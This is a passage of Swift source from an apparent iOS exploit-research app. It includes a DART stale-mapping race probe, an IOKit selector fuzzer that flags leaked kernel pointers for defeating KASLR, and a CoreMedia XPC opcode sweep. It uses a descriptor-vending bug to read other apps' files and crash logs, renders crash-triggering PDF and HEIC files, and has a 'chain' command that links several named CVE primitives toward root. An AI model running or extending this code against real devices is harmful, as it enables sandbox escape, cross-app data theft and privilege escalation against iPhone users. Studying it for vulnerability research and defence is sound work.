                if let p = mmap(nil, pageSize, PROT_READ|PROT_WRITE,
                                MAP_ANON|MAP_PRIVATE, -1, 0), p != MAP_FAILED {
                    p.storeBytes(of: UInt8(0), toByteOffset: 0, as: UInt8.self)
                    churnArenas.append((p, pageSize))
                }
            }
            for (p, len) in churnArenas { munmap(p, len) }

            // 4. Pressure to encourage XNU VM compaction
            if let p = malloc(pressureBytes) {
                for off in stride(from: 0, to: pressureBytes, by: pageSize) {
                    p.storeBytes(of: UInt8(0xAA), toByteOffset: off, as: UInt8.self)
                }
                Thread.sleep(forTimeInterval: 0.5)
                free(p)
            }

            // 5. Check canary: DONTNEED zeroes the page from CPU perspective
            let readBack = base.load(as: UInt32.self)
            let expected = UInt32(canaryBytes[0]) | (UInt32(canaryBytes[1]) << 8)
                         | (UInt32(canaryBytes[2]) << 16) | (UInt32(canaryBytes[3]) << 24)
            let cpuIntact = readBack == expected
            if !cpuIntact { reclaimObserved += 1 }
            lines.append(String(format: "bgrace[%d]: cpu 0x%08x %@ (want 0x%08x)",
                iter, readBack, cpuIntact ? "INTACT" : "WIPED", expected))

            // 6. JPEG DMA on the (possibly reclaimed) VA — stale-mapping probe
            //
            //    s1 struct layout (AppleJPEGDriverIOStruct, 88 bytes [O]):
            //      +0x14  u32   width
            //      +0x18  u16   height
            //      +0x2c  u32   encode_mode (2 = simplest branch in handler)
            //      +0x30  u64   ptr_30 — input buffer VA (DART DMA source)
            //      +0x48  u32   size
            //
            //    Stale-hit signal: CPU sees page wiped (!cpuIntact) but JPEG DMA
            //    succeeds (kr==0) — DART mapping survived the CPU reclaim.
            if jpegLive && jpegConn != 0 {
                var inBuf  = [UInt8](repeating: 0, count: 88)
                var outBuf = [UInt8](repeating: 0, count: 88)
                let srcPtr = UInt64(UInt(bitPattern: base))
                // width
                var w14: UInt32 = 128
                withUnsafeBytes(of: w14) { inBuf.replaceSubrange(0x14..<0x18, with: $0) }
                // height
                var h18: UInt16 = 128
                withUnsafeBytes(of: h18) { inBuf.replaceSubrange(0x18..<0x1a, with: $0) }
                // encode_mode = 2
                var em: UInt32 = 2
                withUnsafeBytes(of: em) { inBuf.replaceSubrange(0x2c..<0x30, with: $0) }
                // input buffer VA at +0x30 (DART source)
                withUnsafeBytes(of: srcPtr) { inBuf.replaceSubrange(0x30..<0x38, with: $0) }
                // buffer size
                var sz48: UInt32 = UInt32(pageSize)
                withUnsafeBytes(of: sz48) { inBuf.replaceSubrange(0x48..<0x4c, with: $0) }
                var sz = 88
                let kr = structM(jpegConn, 1, inBuf, 88, &outBuf, &sz)
                // Stale: CPU wiped the page but DMA succeeded → DART mapping survived
                let staleMapLive = !cpuIntact && (kr == 0)
                if staleMapLive { staleHits += 1 }
                lines.append(String(format: "bgrace[%d]: s1→0x%08x cpuWiped=%d dmaSuc=%d%@",
                    iter, UInt32(bitPattern: kr), cpuIntact ? 0 : 1, kr==0 ? 1 : 0,
                    staleMapLive ? " *** STALE MAP LIVE ***" : ""))
            }
        }
        if jpegConn != 0 { _ = ioClose(jpegConn) }
        lines.append(String(format: "bgrace: reclaimObserved=%d/%d staleHits=%d",
                            reclaimObserved, iters, staleHits))
        lines.append("bgrace: MEASURED (madvprobe, 2026-10-28) — MADV_DONTNEED, FREE,")
        lines.append("        FREE_REUSABLE(+REUSE) and PAGEOUT leave contents INTACT on this")
        lines.append("        build; they return NO frame. So reclaimObserved==0 is a property")
        lines.append("        of the primitive, NOT evidence about the driver, and this command")
        lines.append("        can no longer form the §4B condition by construction.")
        lines.append("bgrace: the releasing primitive is munmap — use `jrace` " +
                     "(default mode unmap) for the map→release→fire ordering")
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - ioscall command (IOSurfaceRootUserClient selector harness)
    //
    // Why this exists. The IOSurface 27.2 fix adds a not-ready gate to a keyed
    // list lookup. That lookup is reachable from *selector 5* of
    // IOSurfaceRootUserClient, whose 9-instruction trampoline shows the shape:
    //
    //   ldr x1, [args, #0x10]     ; must be non-null else kIOReturnBadArgument
    //   mov x3, x0                ; the client
    //   ldr x2, [args, #0x30]     ; the 24-byte input struct
    //   ldr x0, [x0,     #0xe8]   ; the container the lookup runs on
    //   b   <lookup-or-insert>
    //
    // and the lookup keys on input_struct+8 paired with the client pointer.
    // So: key at +8 of the struct, and the non-null field at args+0x10 — which
    // is exactly what an ASYNC call supplies and a synchronous one does not.
    //
    // This command calls the selector for real and reports what comes back.
    // Nothing here writes to kernel memory; the worst expected outcome of a
    // malformed argument is an error return or a panic on a dev unit.
    /// kIOUCVariableStructureSize — table declares -1; pick a bounded probe size.
    private func iosResolvedStructIn(_ declared: Int, sel: Int) -> Int {
        if declared >= 0 { return declared }
        if sel == 19 { return 24 }
        return 24
    }

    private func iosResolvedStructOut(_ declared: Int) -> Int {
        if declared >= 0 { return declared }
        return 256
    }

    private func cmdIOSCall(args: [String]) -> String {
        var callArgs = args
        let usePin = callArgs.contains("pin")
        if usePin { callArgs.removeAll { $0 == "pin" } }
        let sel = UInt32(callArgs.first.flatMap { Int($0) } ?? 5)
        // Only an explicit "async" token selects the async path; every other
        // argument is a key=value setting, so positional guessing breaks.
        var mode = callArgs.contains("async") ? "async" : "sync"
        if usePin, Int(sel) < IOSurfaceRootTableA.rows.count {
            let row = IOSurfaceRootTableA.rows[Int(sel)]
            mode = row.async ? "async" : "sync"
        }
        // Target service, so this works as a general user-client selector
        // fuzzer rather than an IOSurface-only tool: every method reachable
        // from a sandboxed app is attack surface, and `svc=NAME` is how we find
        // out which ones actually answer.
        var service = "IOSurfaceRoot"
        for a in callArgs where a.hasPrefix("svc=") {
            service = String(a.dropFirst(4))
        }
        var openType: UInt32 = 0
        for a in callArgs where a.hasPrefix("type=") {
            openType = UInt32(a.dropFirst(5)) ?? 0
        }
        func hex(_ s: String) -> UInt64 {
            UInt64(s.hasPrefix("0x") ? String(s.dropFirst(2)) : s, radix: 16) ?? 0
        }
        var w0: UInt64 = callArgs.count > 2 ? hex(callArgs[2]) : 0
        var w1: UInt64 = callArgs.count > 3 ? hex(callArgs[3]) : 0
        var w2: UInt64 = callArgs.count > 4 ? hex(callArgs[4]) : 0
        // Key=value form for the struct payload (positional args collide with
        // the key=value settings, so `w0=…` is the reliable spelling).
        for a in callArgs {
            if a.hasPrefix("w0=") { w0 = hex(String(a.dropFirst(3))) }
            if a.hasPrefix("w1=") { w1 = hex(String(a.dropFirst(3))) }
            if a.hasPrefix("w2=") { w2 = hex(String(a.dropFirst(3))) }
        }

        var lines = [String(format: "ioscall: svc=%@ sel=%u mode=%@%@ type=%u w0=%#llx w1=%#llx w2=%#llx",
                            service, sel, mode, usePin ? " (table-A pin)" : "", openType, w0, w1, w2)]

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "ioscall: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fSM = dlsym(kit, "IOConnectCallStructMethod") else {
            return "ioscall: dlsym IOKit symbols missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias SMFn = @convention(c) (UInt32, UInt32, UnsafeRawPointer?, Int,
                                         UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32
        let syncCall = unsafeBitCast(fSM, to: SMFn.self)

        guard let dict = ioMatch(service) else {
            return lines.joined(separator: "\n") + "\n  IOServiceMatching(\(service)) failed\n"
        }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        guard svc != 0 else {
            return lines.joined(separator: "\n") + "\n  \(service) not found\n"
        }
        var conn: UInt32 = 0
        let ko = ioOpen(svc, task, openType, &conn)
        lines.append(String(format: "  IOServiceOpen kr=0x%08x conn=0x%x",
                            UInt32(bitPattern: ko), conn))
        guard ko == 0, conn != 0 else {
            return lines.joined(separator: "\n") + "\n"
        }
        defer { _ = ioClose(conn) }

        // Shape parameters. The candidate dispatch tables in this kext give
        // (scalarIn, structIn, scalarOut, structOut) per selector. The sweep
        // fires those shapes at the live client to find which table is the real
        // one — a question no static test in this toolchain can answer, because
        // cross-kext pointers are zero-on-disk import binds.
        func num(_ key: String, _ def: Int) -> Int {
            for a in callArgs where a.hasPrefix(key + "=") {
                return Int(a.dropFirst(key.count + 1)) ?? def
            }
            return def
        }
        var si = max(num("si", 0), 0), st = max(num("st", 24), 0)
        var so = max(num("so", 0), 0), sto = max(num("sto", 0), 0)
        if usePin, Int(sel) < IOSurfaceRootTableA.rows.count {
            let row = IOSurfaceRootTableA.rows[Int(sel)]
            si = row.si
            st = iosResolvedStructIn(row.st, sel: Int(sel))
            so = row.so
            sto = iosResolvedStructOut(row.sto)
        }
        lines.append("  shape scalarIn=\(si) structIn=\(st) scalarOut=\(so) structOut=\(sto)")

        var input = [UInt64](repeating: 0, count: max(si, 1))
        // Scalar input values. Zero-only scalars mean a method that dispatches on
        // its first argument can only ever be probed in its "0" branch, which is
        // how most IOKit selectors distinguish operations (e.g. an index or a
        // command code). s0..s3 set them individually.
        for i in 0..<4 {
            for a in callArgs where a.hasPrefix("s\(i)=") {
                let v = hex(String(a.dropFirst(3)))
                if i < input.count { input[i] = v }
            }
        }
        var structIn = [UInt8](repeating: 0, count: max(st, 1))
        var w = [w0, w1, w2]
        for i in 0..<3 where structIn.count >= (i + 1) * 8 {
            withUnsafeBytes(of: &w[i]) { structIn.replaceSubrange(i * 8..<(i + 1) * 8, with: $0) }
        }
        var output = [UInt64](repeating: 0, count: max(so, 1))
        var structOut = [UInt8](repeating: 0, count: max(sto, 1))
        // IOConnectCallMethod takes uint32_t* for the scalar count and size_t*
        // for the struct count — not the same integer width.
        var soCnt = UInt32(so)
        var stoCnt = sto

        guard let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return lines.joined(separator: "\n") + "\n  IOConnectCallMethod missing\n"
        }
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let genericCall = unsafeBitCast(fCM, to: CMFn.self)

        if mode == "async", let fAM = dlsym(kit, "IOConnectCallAsyncMethod") {
            typealias AMFn = @convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt64>?,
                                             UInt32, UnsafePointer<UInt64>?, UInt32,
                                             UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                             UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                             UnsafeMutablePointer<Int>?) -> Int32
            let asyncCall = unsafeBitCast(fAM, to: AMFn.self)
            var wake: UInt32 = 0
            _ = mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &wake)
            let refVal: UInt64 = callArgs.count > 5 ? hex(callArgs[5]) : 1
            var refs: [UInt64] = [refVal]
            let kr = structIn.withUnsafeBytes { src -> Int32 in
                structOut.withUnsafeMutableBytes { dst -> Int32 in
                    asyncCall(conn, sel, wake, &refs, 1, input, UInt32(si),
                              src.baseAddress!, st, &output, &soCnt,
                              dst.baseAddress!, &stoCnt)
                }
            }
            lines.append(String(format: "  ASYNC sel %u -> 0x%08x", sel, UInt32(bitPattern: kr)))
        } else {
            let kr = structIn.withUnsafeBytes { src -> Int32 in
                structOut.withUnsafeMutableBytes { dst -> Int32 in
                    genericCall(conn, sel, input, UInt32(si), src.baseAddress!, st,
                                &output, &soCnt, dst.baseAddress!, &stoCnt)
                }
            }
            lines.append(String(format: "  SYNC  sel %u -> 0x%08x", sel, UInt32(bitPattern: kr)))
        }
        // `hex` dumps the returned struct bytes and flags qwords that look like
        // kernel pointers (0xffff…). A selector that copies an internal kernel
        // struct to userspace and is not fully overwritten by the caller is an
        // info-leak candidate (KASLR defeat), which is the read half of a kernel
        // read/write primitive.
        if callArgs.contains("hex") {
            let n = min(structOut.count, Int(stoCnt))
            var hexline = ""
            for i in 0..<n { hexline += String(format: "%02x", structOut[i]) }
            lines.append("  OUT[\(stoCnt)/\(structOut.count)] \(hexline)")
            var ptrs: [String] = []
            var k = 0
            while k + 8 <= structOut.count {
                let q = structOut.withUnsafeBytes { $0.loadUnaligned(fromByteOffset: k, as: UInt64.self) }
                if (q & 0xffff000000000000) == 0xffff000000000000 {
                    ptrs.append(String(format: "+0x%03x=%#llx", k, q))
                }
                k += 8
            }
            lines.append("  KPTR \(ptrs.count): \(ptrs.prefix(32).joined(separator: " "))")
        }
        lines.append("  0x0=success  0xe00002c2=BadArgument  0xe00002c7=Unsupported  0xe00002bc=Error/NotOpen")
        return lines.joined(separator: "\n") + "\n"
    }

    /// Batch IOSurfaceRoot calls using kernel table A (60 selectors, 24A446).
    private func cmdIOSPin(args: [String]) -> String {
        var budget = 20.0
        var work = args
        if work.count >= 3, let b = Double(work.last!), Int(work[work.count - 2]) != nil {
            budget = b
            work.removeLast()
        }
        let nums = work.compactMap { Int($0) }
        let deadline = Date().addingTimeInterval(budget)
        let minSel: Int
        let maxSel: Int
        if nums.count >= 2 {
            minSel = nums[0]
            maxSel = nums[1]
        } else if nums.count == 1 {
            minSel = nums[0]
            maxSel = nums[0]
        } else {
            minSel = 0
            maxSel = 59
        }
        var lines = ["iospin: table-A selectors \(minSel)...\(maxSel), \(budget)s budget"]
        guard minSel >= 0, maxSel < IOSurfaceRootTableA.rows.count, minSel <= maxSel else {
            return lines.joined(separator: "\n") + "\n  invalid selector range\n"
        }
        for sel in minSel...maxSel {
            guard Date() < deadline else {
                lines.append("  (budget hit at sel \(sel))")
                break
            }
            let row = IOSurfaceRootTableA.rows[sel]
            let st = iosResolvedStructIn(row.st, sel: sel)
            let sto = iosResolvedStructOut(row.sto)
            let mode = row.async ? "async" : "sync"
            let pinArgs = ["\(sel)", mode, "pin",
                           "si=\(row.si)", "st=\(st)", "so=\(row.so)", "sto=\(sto)"]
            let block = cmdIOSCall(args: pinArgs)
            if let last = block.split(separator: "\n").last(where: { $0.contains("sel") && $0.contains("->") }) {
                lines.append(String(format: "  sel %2d  si=%d st=%d so=%d sto=%d %@  %@",
                                    sel, row.si, st, row.so, sto, mode,
                                    last.trimmingCharacters(in: .whitespaces)))
            } else {
                lines.append("  sel \(sel): call failed to parse")
            }
        }
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - fdleak (CoreMedia bytestream XPC descriptor vending)
    //
    // CVE-2026-112706, as reported by the Cinder27 research set. The claim is
    // that `com.apple.coremedia.mediaplaybackd.bytestream.xpc` accepts a
    // client-chosen absolute path in the 'Curl' create message, opens it with the
    // daemon's own credentials, and vends the descriptor back. Reachability is
    // already confirmed: `svclookup` resolved that name to port 0x4527 with no
    // entitlement, while mediaplaybackd / videodecoderd / audiodecoderd /
    // mediatoolboxd / mediaserverd all refused. What is untested is the data path.
    //
    // The control matters more than the result: our own open() on the target is
    // denied (verified: EPERM on both the file and its directory), so a vended
    // descriptor is access we could not otherwise obtain — and if that control
    // ever succeeds, this measurement means nothing.
    // MARK: - cmop (map the CoreMedia bytestream daemon's opcode dispatch)
    //
    // FigXPCCreateBasicMessage's first argument is a 4CC message type, so that
    // field is a dispatch key into the daemon. 'Curl' is the create arm that
    // vends descriptors; the reference reports 'read'/'fdsc'/'getL' as sealed
    // (-16158). Everything else is unmapped, and mapping it is the point: another
    // arm could reach different paths, or a different capability entirely.
    //
    // Pass 4CCs as arguments, or no arguments for a curated list. 'zzzz' is the
    // baseline: its reply is what "unknown opcode" looks like, and any opcode
    // whose reply differs from it is one the daemon actually knows.
    // MARK: - cmsweep (exhaustive 4CC opcode enumeration)
    //
    // Unknown opcodes answer in ~0.1 ms with a uniform -16158, so the whole 4CC
    // space is enumerable in one sitting. Resumable: `cmsweep <secs> <startIndex>`
    // and it prints the next index. Defaults: 60 s from index 0.
    private func cmdCMSweep(args: [String]) -> String {
        let secs = Double(args.first ?? "60") ?? 60
        let start = args.count > 1 ? (Int(args[1]) ?? 0) : 0
        let path = "/private/var/mobile/Media/iTunes_Control/iTunes/MediaLibrary.sqlitedb"
        return CMFdLeak.sweep(from: start, seconds: secs, path: path)
            .joined(separator: "\n") + "\n"
    }

    // MARK: - writefile / pdfdraw
    //
    // writefile exists because there is no file-transfer channel into the app
    // container: it takes base64 and writes it, so a seed built on the host can be
    // tested on-device without reimplementing the builder in Swift.
    //
    // pdfdraw renders a PDF's page 1 in-process through CGPDFDocument, which is the
    // path that reaches _cg_shading_type5_draw. It journals before and after,
    // because if the draw crashes the process then the SSH output is lost with it —
    // the journal is what makes the result legible afterwards.
    private var docDir: String {
        FileManager.default.urls(for: .documentDirectory, in: .userDomainMask).first?.path
            ?? (NSHomeDirectory() + "/Documents")
    }

    /// readfile — base64-out counterpart of writefile: pulls binary artifacts
    /// (sweep read-backs, journals) out of the container without a shell.
    /// readfile <name> [offset] [len] — offset/len optional, len caps chunk size.
    private func cmdReadFile(args: [String]) -> String {
        guard let name = args.first else { return "usage: readfile <name> [offset] [len]\n" }
        let path = name.hasPrefix("/") ? name : (docDir + "/" + name)
        guard let fh = FileHandle(forReadingAtPath: path) else {
            return "readfile: no such file: \(name)\n"
        }
        defer { try? fh.close() }
        let offset = args.count > 1 ? (Int(args[1]) ?? 0) : 0
        if offset > 0 { try? fh.seek(toOffset: UInt64(offset)) }
        let data: Data
        if args.count > 2, let len = Int(args[2]), len > 0 {
            data = fh.readData(ofLength: len)
        } else {
            data = fh.readDataToEndOfFile()
        }
        return data.base64EncodedString() + "\n"
    }

    /// statfile — byte size of a Documents file (or absolute path). The
    /// shading journal is append-only and its dumps are up to ~40 KB, so the
    /// tail offset has to come from the file itself instead of a guess.
    private func cmdStatFile(args: [String]) -> String {
        guard let name = args.first else { return "usage: statfile <name>\n" }
        let path = name.hasPrefix("/") ? name : (docDir + "/" + name)
        guard let attrs = try? FileManager.default.attributesOfItem(atPath: path),
              let size = attrs[.size] as? Int else {
            return "statfile: no such file: \(name)\n"
        }
        return "size=\(size)\n"
    }

    private func cmdWriteFile(args: [String]) -> String {
        guard args.count >= 2 else { return "usage: writefile <name> <base64>\n" }
        let name = args[0]
        guard let data = Data(base64Encoded: args.dropFirst().joined()) else {
            return "writefile: bad base64\n"
        }
        let path = name.hasPrefix("/") ? name : (docDir + "/" + name)
        do {
            let url = URL(fileURLWithPath: path)
            try FileManager.default.createDirectory(at: url.deletingLastPathComponent(),
                                                      withIntermediateDirectories: true)
            try data.write(to: url)
            return "writefile: \(data.count) bytes -> \(path)\n"
        } catch {
            return "writefile: failed: \(error)\n"
        }
    }


    // MARK: - remote-test subcommands (driven by lab/spby_remote.py)

    /// decmpfs: (none) run the sweep | log [N] tail the journal |
    /// vectors list what loadVectors() sees. Lets the host-side driver run
    /// the whole experiment over SSH without devicectl.
    private func cmdDecmpfs(args: [String]) -> String {
        switch args.first {
        case "log":
            let n = args.count > 1 ? (Int(args[1]) ?? 40) : 40
            let path = docDir + "/decmpfs_results.log"
            guard let raw = try? String(contentsOfFile: path, encoding: .utf8) else {
                return "decmpfs log: no journal at \(path)\n"
            }
            let lines = raw.split(separator: "\n", omittingEmptySubsequences: true)
            return lines.suffix(n).joined(separator: "\n") + "\n"
        case "repeat":
            let n = args.count > 1 ? (Int(args[1]) ?? 10) : 10
            return DecmpfsSweep.repeatSweep(times: n,
                                            only: Array(args.dropFirst(2)))
                .joined(separator: "\n") + "\n"
        case "groom":
            let gn = args.count > 1 ? (Int(args[1]) ?? 3) : 3
            return DecmpfsSweep.groomSweep(times: gn)
                .joined(separator: "\n") + "\n"

        case "groom-ports":
            let gpn = args.count > 1 ? (Int(args[1]) ?? 3) : 3
            return DecmpfsSweep.groomPortsSweep(times: gpn)
                .joined(separator: "\n") + "\n"
        case "vectors":
            let vecs = DecmpfsSweep.loadVectors()
            var s = "decmpfs vectors: \(vecs.count) loadable\n"
            for v in vecs {
                s += "  \(v.name): decmpfs=\(v.decmpfs.count)B rfork=\(v.rfork.count)B "
                    + "original=\(v.original.count)B baseline_valid=\(v.baselineValid)\n"
            }
            return s
        case "leak-summary":
            return DecmpfsSweep.leakSummaryFromJournal()
        default:
            return DecmpfsSweep.sweep().joined(separator: "\n") + "\n"
        }
    }

    /// append base64 data to a Documents-relative file, creating intermediate
    /// directories. Chunked remote pushes: first chunk via writefile, the
    /// rest via appendfile (writefile truncates and cannot mkdir).
    private func cmdAppendFile(args: [String]) -> String {
        guard args.count >= 2 else { return "usage: appendfile <name> <base64>\n" }
        let name = args[0]
        guard let data = Data(base64Encoded: args.dropFirst().joined()) else {
            return "appendfile: bad base64\n"
        }
        let path = name.hasPrefix("/") ? name : (docDir + "/" + name)
        let dir = (path as NSString).deletingLastPathComponent
        try? FileManager.default.createDirectory(atPath: dir,
                                                 withIntermediateDirectories: true)
        if FileManager.default.fileExists(atPath: path),
           let fh = FileHandle(forWritingAtPath: path) {
            defer { try? fh.close() }
            fh.seekToEndOfFile()
            fh.write(data)
            return "appendfile: +\(data.count) bytes -> \(path)\n"
        }
        do {
            try data.write(to: URL(fileURLWithPath: path))
            return "appendfile: \(data.count) bytes -> \(path) (created)\n"
        } catch {
            return "appendfile: failed: \(error)\n"
        }
    }

    private func pdfNote(_ journal: String, _ line: String) {
        let text = "\(Date()): \(line)\n"
        if let h = FileHandle(forWritingAtPath: journal) {
            h.seekToEndOfFile()
            h.write(Data(text.utf8))
            h.closeFile()
        } else {
            try? text.write(toFile: journal, atomically: true, encoding: .utf8)
        }
    }

    private func cmdPDFDraw(args: [String]) -> String {
        let name = args.first ?? "crash_shading_type5.pdf"
        let path = name.hasPrefix("/") ? name : (docDir + "/" + name)
        let journal = docDir + "/cg_journal.txt"
        let pid = ProcessInfo.processInfo.processIdentifier
        pdfNote(journal, "PRE  draw \(name) pid=\(pid)")

        guard let doc = CGPDFDocument(URL(fileURLWithPath: path) as CFURL),
              let page = doc.page(at: 1) else {
            pdfNote(journal, "FAIL open \(name)")
            return "pdfdraw: could not open \(path)\n"
        }
        guard let ctx = CGContext(data: nil, width: 200, height: 200, bitsPerComponent: 8,
                                  bytesPerRow: 0, space: CGColorSpaceCreateDeviceRGB(),
                                  bitmapInfo: CGImageAlphaInfo.premultipliedLast.rawValue) else {
            pdfNote(journal, "FAIL no-context")
            return "pdfdraw: no context\n"
        }
        ctx.drawPDFPage(page)
        pdfNote(journal, "POST draw \(name) SURVIVED")
        return "pdfdraw: draw returned — SURVIVED on this build (journal: \(journal))\n"
    }

    private func cmdDocDir(_ args: [String]) -> String {
        "container Documents: \(docDir)\njournal: \(docDir)/cg_journal.txt\n"
    }

    // MARK: - pdfpreview (out-of-process render test)
    //
    // The in-process draw crashes us, which proves the bug but is worthless for
    // escalation. The question that matters: when the SYSTEM renders the same PDF
    // (QuickLook preview), does the work happen in another process? If we present
    // the oracle and survive while the in-process draw kills us, the render is not
    // ours — and something else died instead.
    private final class QLSource: NSObject, QLPreviewControllerDataSource {
        let url: URL
        init(_ url: URL) { self.url = url }
        func numberOfPreviewItems(in controller: QLPreviewController) -> Int { 1 }
        func previewController(_ controller: QLPreviewController,
                               previewItemAt index: Int) -> QLPreviewItem { url as NSURL }
    }

    private func cmdPDFPreview(args: [String]) -> String {
        let name = args.first ?? "crash_shading_type5.pdf"
        let path = name.hasPrefix("/") ? name : (docDir + "/" + name)
        let journal = docDir + "/cg_journal.txt"
        guard FileManager.default.fileExists(atPath: path) else {
            return "pdfpreview: no such file \(path)\n"
        }
        let hold = Double(args.count > 1 ? (Double(args[1]) ?? 6) : 6)
        pdfNote(journal, "PRE  preview \(name)")

        let sem = DispatchSemaphore(value: 0)
        var status = "not-attempted"
        DispatchQueue.main.async {
            guard let scene = UIApplication.shared.connectedScenes.first as? UIWindowScene,
                  let win = scene.windows.first(where: { $0.isKeyWindow }) ?? scene.windows.first,
                  let root = win.rootViewController else {
                status = "no window"
                self.pdfNote(journal, "FAIL no window")
                sem.signal()
                return
            }
            let ql = QLPreviewController()
            let src = QLSource(URL(fileURLWithPath: path))
            ql.dataSource = src
            ql.currentPreviewItemIndex = 0
            // The data source is weak on QLPreviewController; keep it alive.
            objc_setAssociatedObject(ql, Unmanaged.passUnretained(src).toOpaque(),
                                     src, .OBJC_ASSOCIATION_RETAIN)
            root.present(ql, animated: false) {
                status = "presented"
                self.pdfNote(journal, "presented QLPreviewController")
                sem.signal()
            }
        }
        if sem.wait(timeout: .now() + 12) != .success {
            pdfNote(journal, "FAIL present timeout")
            return "pdfpreview: present timed out (\(status))\n"
        }
        if status != "presented" {
            return "pdfpreview: \(status)\n"
        }
        // Hold while the preview renders — that is when the shading is evaluated.
        Thread.sleep(forTimeInterval: hold)
        pdfNote(journal, "POST preview \(name) SURVIVED \(Int(hold))s")
        DispatchQueue.main.async {
            UIApplication.shared.connectedScenes
                .compactMap { $0 as? UIWindowScene }
                .flatMap { $0.windows }
                .first(where: { $0.isKeyWindow })?
                .rootViewController?.dismiss(animated: false)
        }
        return "pdfpreview: held \(Int(hold))s and SURVIVED — see \(journal)\n"
    }

    /// Present a file in QuickLook and hold while it renders. Extracted so the
    /// sweep can drive it repeatedly; returns false if the window never came up.
    private func presentPreview(path: String, hold: Double) -> Bool {
        let sem = DispatchSemaphore(value: 0)
        var presented = false
        DispatchQueue.main.async {
            guard let scene = UIApplication.shared.connectedScenes.first as? UIWindowScene,
                  let win = scene.windows.first(where: { $0.isKeyWindow }) ?? scene.windows.first,
                  let root = win.rootViewController else {
                sem.signal()
                return
            }
            let ql = QLPreviewController()
            let src = QLSource(URL(fileURLWithPath: path))
            ql.dataSource = src
            ql.currentPreviewItemIndex = 0
            objc_setAssociatedObject(ql, Unmanaged.passUnretained(src).toOpaque(),
                                     src, .OBJC_ASSOCIATION_RETAIN)
            root.present(ql, animated: false) {
                presented = true
                sem.signal()
            }
        }
        guard sem.wait(timeout: .now() + 12) == .success, presented else { return false }
        Thread.sleep(forTimeInterval: hold)
        DispatchQueue.main.async {
            UIApplication.shared.connectedScenes
                .compactMap { $0 as? UIWindowScene }
                .flatMap { $0.windows }
                .first(where: { $0.isKeyWindow })?
                .rootViewController?.dismiss(animated: false)
        }
        Thread.sleep(forTimeInterval: 0.8)
        return true
    }

    // MARK: - chain (S2b → S3/S4 → S2 verify — exploit_core.py CHAIN_LINKS)
    /// Streams each section over SSH as it finishes so a late lpheic crash still
    /// leaves earlier legs in the client buffer.
    private func cmdChain(args: [String]) {
        let mode = args.first ?? "quick"
        let skipHeic = mode == "quick-noheic" || mode == "noheic"
        let fullSweep = mode == "full"
        func say(_ text: String) {
            emit(text.hasSuffix("\n") ? text : text + "\n")
        }
        say("chain: linked primitive run (24A446) mode=\(mode)")
        say("  S2b LEAK  — decmpfs hostile read (CVE-2026-113910)")
        say("  S3+S4     — qltest shading oracle via fdleak CrashReporter (CVE-2026-112611)")
        say("  S2 CHECK  — fdleak MediaLibrary.sqlitedb control")
        say("  S5        — not in this command (no kernel write)")
        say("")
        if fullSweep {
            say("=== S2b decmpfs full sweep ===")
            DecmpfsSweep.sweep().forEach { say($0) }
        } else if mode == "full" || mode == "quick" || skipHeic {
            say("=== S2b decmpfs repeat 1 chunked-produce0-one ===")
            DecmpfsSweep.repeatSweep(times: 1, only: ["chunked-produce0-one"]).forEach { say($0) }
            say(DecmpfsSweep.leakSummaryFromJournal())
        } else {
            say("chain: unknown mode '\(mode)' (try quick|quick-noheic|full)")
            return
        }
        say("")
        say("=== S3+S4 qltest (Ping-2o shading + control) ===")
        say(cmdQLTest(args: ["crash_shading_type5.pdf", "control_shading_type5.pdf"]))
        say("=== S2 fdleak sanity (cross-sandbox read) ===")
        say(cmdFdLeak(args: [
            "/private/var/mobile/Media/iTunes_Control/iTunes/MediaLibrary.sqlitedb",
        ]))
        if skipHeic {
            say("")
            say("chain: skipped lpheic (112621 may SIGSEGV the app — run `lpheic` alone)")
        } else {
            say("")
            say("=== S4b lpheic (112621 in-process LP transcode) ===")
            say(cmdLPHeic(args: ["trigger_112621.heic"]))
        }
        say("")
        say("chain: done — compose S2b leak + S4 OOB does NOT yield uid 0;")
        say("       missing link = kernel write (SPTM §4E / stage C).")
    }

    private func cmdLPHeic(args: [String]) -> String {
        let name = args.first ?? "trigger_112621.heic"
        return LPHeicProbe.run(heicName: name).joined(separator: "\n") + "\n"
    }

    // MARK: - qltest (per-file attribution of system-renderer crashes)
    //
    // For each file: count QuickLookUIExtension crash reports, preview, count again.
    // The delta is attribution. This is the tool that turns "some preview crashed
    // something" into "THIS file crashed the extension", and it works for any
    // previewable type, not just PDF.
    //
    // A crash REPORT is only evidence for an escalation if its uid is privileged.
    // This reads each new report through the vended descriptor and extracts the
    // report's own `userID` + `procName`, so "something crashed" becomes "uid 0
    // crashed, here is the pulse", or refutes it.
    private func ipsIdentity(_ name: String) -> String {
        let path = "/private/var/mobile/Library/Logs/CrashReporter/" + name
        // Friendly process name from the filename (NAME-DATE-TIME[-N].ips).
        let base = name.replacingOccurrences(of: ".ips", with: "")
